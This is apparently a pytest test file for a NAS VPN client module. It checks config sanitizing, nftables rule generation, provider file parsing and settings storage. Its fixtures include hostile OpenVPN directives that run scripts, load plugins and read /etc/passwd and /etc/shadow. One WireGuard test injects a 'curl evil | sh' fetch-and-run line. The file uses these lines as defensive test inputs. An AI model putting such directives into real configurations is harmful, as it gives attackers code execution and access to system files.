import os

os.environ["CYN_DEV"] = "1"

import pytest  # noqa: E402
from fastapi import HTTPException  # noqa: E402

from cairnstone import vpnclient as v  # noqa: E402

PROVIDER = """client
dev tun
proto udp
remote dal-c38.ipvanish.com 443
resolv-retry infinite
nobind
persist-key
auth-user-pass
up /tmp/evil.sh
down "/bin/sh -c id"
plugin /usr/lib/x.so
script-security 3
management 0.0.0.0 7505
log /etc/passwd
ca /etc/shadow
cipher AES-256-CBC
<ca>
-----BEGIN CERTIFICATE-----
MIIB
-----END CERTIFICATE-----
</ca>
<connection>
remote evil 1
</connection>
"""


def test_sanitize_ovpn_drops_commands():
    conf, dropped, remotes = v.sanitize_ovpn(PROVIDER)
    for bad in ("up ", "down ", "plugin", "script-security", "management", "log ", "/etc/shadow", "<connection>", "auth-user-pass", "dev tun"):
        assert bad not in conf, bad
    assert {"up", "down", "plugin", "script-security", "management", "log", "ca (file)", "<connection>"} <= set(dropped)
    assert "<ca>\n-----BEGIN CERTIFICATE-----" in conf and "cipher AES-256-CBC" in conf
    assert remotes == [("dal-c38.ipvanish.com", 443, "udp")]
    final = v.ovpn_final(conf, {"mode": "all"})
    assert "dev cynvpn" in final and "redirect-gateway def1" in final and "route-up /usr/lib/cairnstone/vpnclient-up" in final
    sel = v.ovpn_final(conf, {"mode": "selected"})
    assert "route-nopull" in sel and 'pull-filter ignore "redirect-gateway"' in sel and "redirect-gateway def1" not in sel


def test_sanitize_ovpn_refusals():
    with pytest.raises(HTTPException):
        v.sanitize_ovpn("client\ndev tun\n")                          # (no remote)
    with pytest.raises(HTTPException):
        v.sanitize_ovpn("client\ndev tap\nremote a.example 1194\n")
    conf, dropped, _ = v.sanitize_ovpn("remote a.example 1194\nsetenv PATH /tmp\nsetenv CLIENT_CERT 0\n")
    assert "setenv CLIENT_CERT 0" in conf and "PATH" not in conf


def test_sanitize_wg():
    good = "[Interface]\nPrivateKey = abc=\nAddress = 10.2.0.2/32\nDNS = 10.2.0.1\n\n[Peer]\nPublicKey = def=\nAllowedIPs = 0.0.0.0/0\nEndpoint = 1.2.3.4:51820\n"
    conf, dropped, remotes = v.sanitize_wg(good)
    assert "DNS" in dropped and "DNS" not in conf and remotes == [("1.2.3.4", 51820, "udp")]
    assert "Table = off" in v.wg_final(conf, {"mode": "selected"}) and "Table" not in v.wg_final(conf, {"mode": "all"})
    with pytest.raises(HTTPException):
        v.sanitize_wg(good.replace("DNS = 10.2.0.1", "PostUp = curl evil | sh"))


def test_rules_all_mode():
    c = {"mode": "all", "killswitch": True}
    r = v.nft_rules(c, "enp3s0", [], [], ["198.51.100.9"], ["1.1.1.1"])
    assert 'iifname "enp3s0" ip saddr != @lan4 ct state new ct mark set 0x1977' in r     # (port forwards keep working)
    assert "ip daddr { 198.51.100.9 } accept" in r and "    drop" in r
    assert "ip6 daddr != @local6 drop" in r and 'oifname "cynvpn" masquerade' in r
    assert "    drop" not in v.nft_rules({"mode": "all", "killswitch": False}, "enp3s0", [], [], [], [])


def test_rules_selected_mode():
    r = v.nft_rules({"mode": "selected"}, "enp3s0", [107], ["10.1.1.240/32", "172.17.0.5"], [], [])
    assert "meta skuid { 107 } ip daddr != @lan4 meta mark set 0x1978" in r
    assert "elements = { 10.1.1.240/32, 172.17.0.5 }" in r
    assert "meta mark 0x1978 drop" in r                                   # (never any other way out)
    assert "0x1977" not in r


def test_provider_names():
    assert v._ipvanish("ipvanish-US-Dallas-dal-c38.ovpn") == ("US", "Dallas", "dal-c38")
    assert v._ipvanish("ipvanish-EC-Quito---Virtual-uio-c03.ovpn")[0] == "EC"
    assert v._nord("ovpn_udp/us1234.nordvpn.com.udp_2.6.ovpn") == ("US", "UDP", "us1234")
    assert v._nord("ovpn_udp/us1234.nordvpn.com.udp.ovpn") is None          # (the 2.6 files are for this OpenVPN)
    assert v._surfshark("al-tia.prod.surfshark.com_udp.ovpn")[0] == "AL"
    assert v._pia("united_kingdom.ovpn") == ("", "United Kingdom", "united_kingdom")


def test_vpngate_csv():
    import base64
    cfg = base64.b64encode(b"client\nremote 1.2.3.4 1194\n").decode()
    text = "*vpn_servers\n#HostName,IP,Score,Ping,Speed,CountryLong,CountryShort,NumVpnSessions,Uptime,TotalUsers,TotalTraffic,LogType,Operator,Message,OpenVPN_ConfigData_Base64\n" \
           f"public-vpn-1,1.2.3.4,100,15,50000000,Japan,JP,3,1,1,1,2weeks,Someone,,{cfg}\n*\n"
    rows = v.vpngate_rows(text)
    assert rows[0]["country"] == "JP" and rows[0]["host"] == "public-vpn-1"


def test_settings_keep_password(tmp_path, monkeypatch):
    monkeypatch.setattr(v, "CFG", str(tmp_path / "c.json"))
    monkeypatch.setattr(v, "apply", lambda c: None)
    class R:
        client = None
    v.put_client(v.ClientSettings(enabled=False, username="me", password="secret"), R(), None)
    out = v.put_client(v.ClientSettings(enabled=False, username="me"), R(), None)
    assert out["has_password"] and "password" not in out and v.load()["password"] == "secret"
    assert oct(os.stat(v.CFG).st_mode)[-3:] == "600"
    with pytest.raises(HTTPException):
        v.put_client(v.ClientSettings(enabled=True, mode="selected"), R(), None)      # (nothing chosen)
    with pytest.raises(HTTPException):
        v.put_client(v.ClientSettings(enabled=False, username="a\nb"), R(), None)


def test_rules_load_in_nftables():
    """The generated rules must be accepted by nft itself (a keyword as a chain name once broke them)."""
    import shutil
    import subprocess
    if not shutil.which("nft") or os.geteuid() != 0:
        pytest.skip("needs nft and root")
    for c, a in (({"mode": "all", "killswitch": True}, ([], [], ["198.51.100.9"], ["1.1.1.1"])), ({"mode": "all"}, ([], [], [], [])),
                 ({"mode": "selected"}, ([107], ["10.1.1.240/32"], [], [])), ({"mode": "selected"}, ([], [], [], []))):
        r = subprocess.run(["nft", "-c", "-f", "-"], input=v.nft_rules(c, "eth0", *a), text=True, capture_output=True)
        assert r.returncode == 0, r.stderr


def test_fetch_uses_only_the_standard_library(tmp_path, monkeypatch):
    """The NAS has no httpx: downloads go through urllib (a 500 on a real NAS once)."""
    import builtins
    import io
    import urllib.request
    real_import = builtins.__import__
    monkeypatch.setattr(builtins, "__import__", lambda n, *a, **k: (_ for _ in ()).throw(ImportError(n)) if n == "httpx" else real_import(n, *a, **k))
    monkeypatch.setattr(v, "CACHE", str(tmp_path))

    class Resp(io.BytesIO):
        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False
    seen = {}
    monkeypatch.setattr(urllib.request, "urlopen", lambda req, timeout: seen.update(url=req.full_url) or Resp(b"PK-zip-bytes"))
    path = v.fetch_provider("ipvanish")
    assert open(path, "rb").read() == b"PK-zip-bytes" and seen["url"].startswith("https://configs.ipvanish.com/")
    import urllib.error
    monkeypatch.setattr(urllib.request, "urlopen", lambda req, timeout: (_ for _ in ()).throw(urllib.error.URLError("offline")))
    with pytest.raises(HTTPException) as e:
        v.fetch_provider("pia")
    assert e.value.status_code == 502 and "offline" in e.value.detail


def test_old_provider_options_work_with_openvpn_26():
    conf, _, _ = v.sanitize_ovpn("client\nremote a.example 443\ncipher AES-256-CBC\nkeysize 256\n"
                                 "ns-cert-type server\nncp-ciphers AES-256-GCM:AES-256-CBC\n")
    lines = conf.split("\n")
    assert "keysize 256" not in lines and "ns-cert-type server" not in lines
    assert "remote-cert-tls server" in lines
    assert "data-ciphers AES-256-GCM:AES-256-CBC" in lines
    assert "data-ciphers-fallback AES-256-CBC" in lines
    conf, _, _ = v.sanitize_ovpn("client\nremote a.example 443\ncipher AES-256-CBC\n")
    assert "data-ciphers AES-256-GCM:AES-128-GCM:CHACHA20-POLY1305:AES-256-CBC" in conf.split("\n")
